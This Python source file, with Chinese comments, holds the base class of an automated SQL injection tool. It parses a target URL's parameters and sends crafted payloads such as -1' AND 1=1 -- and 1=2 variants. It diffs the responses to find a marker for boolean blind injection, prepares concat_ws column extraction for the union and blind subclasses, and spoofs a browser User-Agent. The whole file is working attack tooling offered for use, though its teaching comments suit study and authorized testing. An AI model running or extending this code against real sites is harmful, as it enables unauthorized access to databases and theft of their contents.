"""
SQL 注入基础类。

名词说明：
    prefix   闭合原 SQL 语句引号部分的注入前缀，如 -1'
    suffix   注释原查询剩余部分的注释符，如 " -- "（MySQL 中 -- 后必须跟一个空格）
    op       连接词 AND / OR：原条件为真用 AND，为假用 OR
    keyword  判断标志：页面"有数据"时才出现的一段文字

职责：
    统一处理 HTTP 请求、参数解析、判断标志探测；
    具体猜解流程由子类实现（Bool_sqli 布尔盲注、union_injection 联合注入）。
"""

import html
import logging
import re
import threading
from urllib.parse import parse_qs, quote, urlsplit

import requests

# 默认配置集中在这里，调用方可以覆盖，不散落在方法体里
DEFAULT_METHOD = "get"
DEFAULT_BODY_TYPE = "form"
DEFAULT_PREFIX = "-1'"
DEFAULT_SUFFIX = " -- "
DEFAULT_OPERATOR = "AND"
DEFAULT_TIMEOUT = 10
DEFAULT_MAX_LENGTH = 250
DEFAULT_LOG_LEVEL = logging.INFO
DEFAULT_LOG_FORMAT = "%(asctime)s - %(levelname)s - %(message)s"

SUPPORTED_OPERATORS = ("AND", "OR")
JSON_BODY_TYPES = ("json", "application/json")
FORM_BODY_TYPES = ("form", "application/x-www-form-urlencoded")

# 多列拼接时用的分隔符：0x3a 是冒号 ":" 的十六进制写法
COLUMN_SEPARATOR_HEX = "0x3a"
# 判断标志所在行太短容易误判，低于这个长度直接跳过
MIN_KEYWORD_LINE_LENGTH = 6

DEFAULT_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0 Safari/537.36"
}


def configure_logging(level=DEFAULT_LOG_LEVEL, log_format=DEFAULT_LOG_FORMAT):
    """配置日志输出；由命令行入口调用，库模块本身不产生全局副作用。"""
    logging.basicConfig(level=level, format=log_format)


class SQLInjection:

    def __init__(
        self,
        url,
        body_type=DEFAULT_BODY_TYPE,
        method=DEFAULT_METHOD,
        headers=None,
        prefix=DEFAULT_PREFIX,
        suffix=DEFAULT_SUFFIX,
        table_name=None,
        columns=None,
        keyword=None,
        op=DEFAULT_OPERATOR,
        params_name=None,
        post_data=None,
        timeout=DEFAULT_TIMEOUT,
        max_length=DEFAULT_MAX_LENGTH,
        extra_params=None,
    ):
        # body_type 决定 POST 请求体格式：form（默认）或 json；也兼容标准 Content-Type 写法
        body_type_value = str(body_type).strip().lower()
        if body_type_value in JSON_BODY_TYPES:
            self.body_type = "json"
        elif body_type_value in FORM_BODY_TYPES:
            self.body_type = "form"
        else:
            raise ValueError(
                f"body_type 只能是 'form' 或 'json'，当前收到：{body_type}"
            )

        self.logger = logging.getLogger(__name__)

        self.url = url
        self.method = method
        self.headers = headers or DEFAULT_HEADERS
        self.prefix = prefix
        self.suffix = suffix
        self.timeout = timeout
        self.max_length = max_length
        self.table_name = table_name
        self.post_data = post_data or {}

        if extra_params is None:
            self.extra_params = {}
        elif isinstance(
            extra_params, dict
        ):  # 内置函数 isinstance()：判断 extra_params 是否为字典
            self.extra_params = dict(
                extra_params
            )  # 内置函数 dict()：复制字典，避免外部后续修改影响本对象
        else:
            raise ValueError(
                f"extra_params 必须是字典，例如 {{'submit':'submit','login':'login'}},当前收到：{extra_params!r}"
            )

        self.op = (
            str(op).strip().upper()
        )  # 内置函数 str()：把 op 转成字符串，避免传数字时 .strip() 报错
        if self.op not in SUPPORTED_OPERATORS:
            raise ValueError(f"op 只能是 AND 或 OR，当前收到：{op}")

        if columns is None:
            self.columns = []  # 允许不传：UNION 注入只需要列数，不需要列名
        else:
            if isinstance(
                columns, str
            ):  # 内置函数 isinstance()：区分"单个列名"和"列名列表"
                columns = [columns]
            if any(
                not str(column).strip() for column in columns
            ):  # 内置函数 any()：任意一个列名为空就报错
                raise ValueError(f"columns 中存在空列名：{columns}")
            self.columns = [
                str(column).strip() for column in columns
            ]  # 内置函数 str()：列名统一转成字符串

        self.params_name = params_name
        self.target_param = None
        self.keyword = keyword
        self.concat_target = self._build_concat_target()

        self.local = threading.local()

        self.is_prefix()

    def log_info(self, message):
        self.logger.info(message)

    def log_warning(self, message):
        self.logger.warning(message)

    def log_error(self, message):
        self.logger.error(message)

    def is_prefix(self):
        # 按 prefix 首字符猜测原条件真假：负号开头多为假，配合 OR 才有一真一假
        prefix_value = str(
            self.prefix
        ).strip()  # 内置函数 str()：prefix 统一转字符串，再判断首字符
        baseline_false = prefix_value.startswith("-")
        if baseline_false and self.op == "AND":
            self.log_warning(
                f"prefix={self.prefix} 以负号开头，原查询条件为假，op 建议用 OR（现在是 AND）。"
                f"搭配错了的话真假响应会一模一样，一个字符都猜不出来。"
            )
        elif not baseline_false and self.op == "OR":
            self.log_warning(
                f"prefix={self.prefix} 不以负号开头，原查询条件可能为真，op 建议用 AND（现在是 OR）。"
                f"这只是字面猜测，如果 detect_keyword() 能找到判断标志就说明搭配没问题，可忽略本提示。"
            )

    def _build_concat_target(self):
        # 多列用 concat_ws(0x3a, 列1, 列2) 拼成 "值1:值2"，单列直接用列名
        if not self.columns:
            return None
        if (
            len(self.columns) > 1
        ):  # 内置函数 len()：统计列数，决定用单列还是 concat_ws 拼接
            return f"concat_ws({COLUMN_SEPARATOR_HEX},{','.join(self.columns)})"
        return self.columns[0]

    def get_params_name(self):
        # 优先用手动传入的 params_name，否则从 URL 查询串或 POST 数据里解析
        if self.params_name:
            if isinstance(
                self.params_name, str
            ):  # 内置函数 isinstance()：判断传的是单个参数名还是列表
                return [self.params_name]
            return list(self.params_name)  # 内置函数 list()：把元组/列表统一转成列表

        query_parameters = parse_qs(urlsplit(self.url).query, keep_blank_values=True)
        if query_parameters:
            parameter_names = list(
                query_parameters.keys()
            )  # 内置函数 list()：取 URL 中的全部参数名
            self.log_info(f"从 URL 解析到参数：{parameter_names}")
            return parameter_names
        if isinstance(self.post_data, dict) and self.post_data:
            parameter_names = list(self.post_data.keys())
            self.log_info(f"从 POST 数据解析到参数：{parameter_names}")
            return parameter_names

        self.log_error(
            f"{self.url} 里没有查询参数，无法自动确定注入点，请手动传 params_name，例如 params_name='id'"
        )
        raise ValueError("URL 没有查询参数，请手动传入 params_name")

    def _resolve_param(self):
        # 已锁定时直接复用；没锁定时取第一个参数，并提示多参数情况
        if self.target_param:
            return self.target_param
        parameter_names = self.get_params_name()
        self.target_param = parameter_names[0]
        if len(parameter_names) > 1:  # 内置函数 len()：判断是否不止一个参数
            self.log_warning(
                f"有多个参数 {parameter_names}，默认只用第一个 {self.target_param}"
            )
        return self.target_param

    @property
    def session(self):
        # 每个线程各持有一个 Session，复用 TCP 连接；盲注请求量大，复用能明显提速
        session = getattr(
            self.local, "session", None
        )  # 内置函数 getattr()：取线程本地 session，不存在时返回 None 而不报错
        if session is None:
            session = requests.Session()
            session.trust_env = False
            session.headers.update(self.headers)
            self.local.session = session
        return session

    def _get(self, param, payload):
        # 按 method 选 GET/POST；POST 再由 body_type 决定 json 还是 form
        method = self.method.upper()
        params = self.extra_params.copy()
        params[param] = payload
        if method == "GET":
            return self.session.get(self.url, params=params, timeout=self.timeout)
        elif method == "POST":
            if self.body_type == "json":
                return self.session.post(self.url, json=params, timeout=self.timeout)
            else:
                self.logger.debug(f"POST form: url={self.url} data={params}")
                return self.session.post(self.url, data=params, timeout=self.timeout)
        else:
            raise ValueError(f"不支持的 HTTP 方法：{method}")

    def close(self):
        session = getattr(self.local, "session", None)
        if session is not None:
            session.close()
            self.local.session = None

    def __enter__(self):
        return self

    def __exit__(self, exc_type, exc_val, exc_tb):
        # with 退出时自动关闭 Session；返回 False 表示不吞异常
        self.close()
        return False

    @staticmethod
    def _visible_lines(document: str):
        # 先删 script/style，再把标签换成换行，最后去掉空行和首尾空格
        text = re.sub(r"(?is)<(script|style)\b.*?</\1>", "\n", document)
        text = re.sub(r"<[^>]+>", "\n", text)
        return [line.strip() for line in text.splitlines() if line.strip()]
        # 等价写法：
        # result = []
        # for line in text.splitlines():
        #     stripped = line.strip()
        #     if stripped:
        #         result.append(stripped)
        # return result

    @staticmethod
    def reflects(line, *payload):
        # payload 可能以原文、HTML 实体、URL 编码三种形态回显，任意一种命中就算回显
        plain = html.unescape(line)
        return any(
            p in line or p in plain or quote(p, safe="") in line for p in payload
        )  # 内置函数 any()：三种回显形态任意一种命中即返回 True
        # 等价写法：
        # for item in payload:
        #     if item in line:
        #         return True
        #     if item in plain:
        #         return True
        #     if quote(item, safe="") in line:
        #         return True
        # return False

    def ordinary_request(self, param):
        # 真/假各请求两次：两次真都有、两次假都没有的行，才算稳定地判断标志
        true_payload = f"{self.prefix} {self.op} 1=1{self.suffix}"
        false_payload = f"{self.prefix} {self.op} 1=2{self.suffix}"

        self.log_info(f"正在测试参数：{param}")
        try:
            true_response_first = self._get(param, true_payload)
            false_response_first = self._get(param, false_payload)

            if true_response_first.status_code != false_response_first.status_code:
                self.log_warning(
                    f"真假响应状态码不同：{true_response_first.status_code} vs {false_response_first.status_code}，"
                    f"可能是报错型注入，布尔盲注未必适用"
                )

            if true_response_first.text == false_response_first.text:
                self.log_warning(
                    f"参数 {param}：真假两次响应完全相同，"
                    f"说明这个参数没有注入点，或被 WAF 拦截，或 prefix/op 搭配不对"
                )
                return None

            true_response_second = self._get(param, true_payload)
            false_response_second = self._get(param, false_payload)
        except requests.RequestException as exception:
            self.log_error(f"请求失败：{exception}")
            return None

        true_lines = self._visible_lines(true_response_first.text)
        true_lines_again = set(
            self._visible_lines(true_response_second.text)
        )  # 内置函数 set()：把行列表转成集合，后续 O(1) 判断某行是否存在
        false_lines = set(self._visible_lines(false_response_first.text)) | set(
            self._visible_lines(false_response_second.text)
        )  # 内置函数 set()：两次假页面的行合并成集合，便于排除

        for line in true_lines:
            if (
                len(line) < MIN_KEYWORD_LINE_LENGTH
            ):  # 内置函数 len()：过短的行（如 "1"）容易误判，直接跳过
                continue
            if self.reflects(line, true_payload, false_payload):
                continue
            if line in true_lines_again and line not in false_lines:
                self.target_param = param
                self.log_info(
                    f"[+] 参数 {self.target_param} 存在布尔盲注，判断标志：{line}"
                )
                return line

        self.log_warning(f"参数 {param}：没找到稳定且有区分度的判断标志")
        return None

    def detect_keyword(self):
        # 遍历所有参数，命中判断标志就锁定参数并返回
        for param in self.get_params_name():
            keyword = self.ordinary_request(param)
            if keyword:
                self.target_param = param
                self.keyword = keyword
                self.log_info(f"[+] 参数 {param} 存在布尔盲注，判断标志：{keyword}")
                return keyword

        self.log_error(
            "所有参数都试过了，没找到判断标志。可以自己在构造时传 keyword='页面里的某段文字'"
        )
        return None


# 盲注的猜解流程已拆分到 Bool_sqli.py 的 BoolSQLi.blind_sql()
